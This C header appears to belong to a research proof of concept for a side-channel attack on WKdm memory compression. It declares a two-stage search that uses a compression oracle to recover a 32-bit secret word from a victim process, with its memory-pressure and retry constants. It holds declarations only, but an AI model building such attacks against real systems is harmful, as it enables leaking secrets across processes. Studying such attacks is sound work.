#ifndef ATTACK_H
#define ATTACK_H

#include <assert.h>
#include <stdint.h>
#include <sys/types.h>

#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"
#include "protocol.h"

/* Stage 1 multi-slot: 16 candidates + 12 fillers = 28 MISS words. */
#define ATTACK_MULTI_K 16
#define ATTACK_MULTI_FILLER 12
/* MISS-only prefix length used during victim-page discovery and Stage-1 single probes. */
#define ATTACK_FIND_PREFIX_WORDS 27

#define ATTACK_MATCH_DELTA 128
#define ATTACK_NOMATCH_DELTA 192

#define ATTACK_PRESSURE_MARGIN_MB 25
#define ATTACK_CHURN_WORKERS 2
#define ATTACK_ATTACKER_CORE_TAG 1
#define ATTACK_CHURN_CORE_TAG_BASE 2
/* Fraction of each worker region kept resident before cycling pages out. */
#define ATTACK_CHURN_WINDOW_PCT 93

/* classify_decomp decision threshold on (match_votes - nomatch_votes).
 * Decomp's differential oracle is noisier than compression's exact-delta
 * check, so default to a 3-vote lead. */
#define ATTACK_CLASSIFY_MARGIN 2

/* classify_decomp return values */
#define CLASSIFY_UNKNOWN (-1)
#define CLASSIFY_NOMATCH 0
#define CLASSIFY_MATCH 1

#define ATTACK_STAGE1_PROBE_LOW_BITS 0x1u
/* Higher than compression-side because the differential oracle is noisier and
 * many rounds get filtered as "page not yet compressed" — more retries lets
 * the classifier collect enough valid samples to reach the vote margin. */
#define ATTACK_DEFAULT_RETRIES 40

/* Default time to wait for the victim's data page to compress (ms).
 * Workers run continuously; we sleep this long, then trigger READ. */
#define ATTACK_COMP_DETECT_MS_DEFAULT 800

typedef struct {
  int sock_fd;
  pid_t victim_pid;
  uint64_t victim_addr;
} attack_ctx_t;

typedef struct {
  int candidates_tested;
  double calibration_s;   /* time in find_filler / footprint calibration */
  double elapsed_s;       /* search time only, excludes calibration */
} attack_stats_t;

typedef struct {
  wkdm_packet_counts_t counts;  /* filler composition; wkdm_total_packets(&counts) = length in words */
  int match_delta;
  int nomatch_delta;            /* match_delta == nomatch_delta - 64 by construction */
} calibration_t;

typedef struct {
  int found;
  uint32_t recovered_upper;
  int recovered_bit9;
  int groups_tested;
  attack_stats_t stats;
} stage1_result_t;

typedef struct {
  int found;
  uint32_t recovered_word;
  attack_stats_t stats;
  calibration_t calibration;
} stage2_result_t;

/* Stages */
int run_stage1(const attack_ctx_t* ctx, pressure_t* p, int retries, int decision_margin,
               uint32_t scan_lo_upper22, uint32_t scan_hi_upper22, uint64_t comp_wait_ns,
               stage1_result_t* result);
int run_stage2(const attack_ctx_t* ctx, pressure_t* p, int retries, int decision_margin,
               uint32_t recovered_upper, int recovered_bit9, uint64_t comp_wait_ns,
               stage2_result_t* result);
void attack_set_verbose(int v);

#endif /* ATTACK_H */
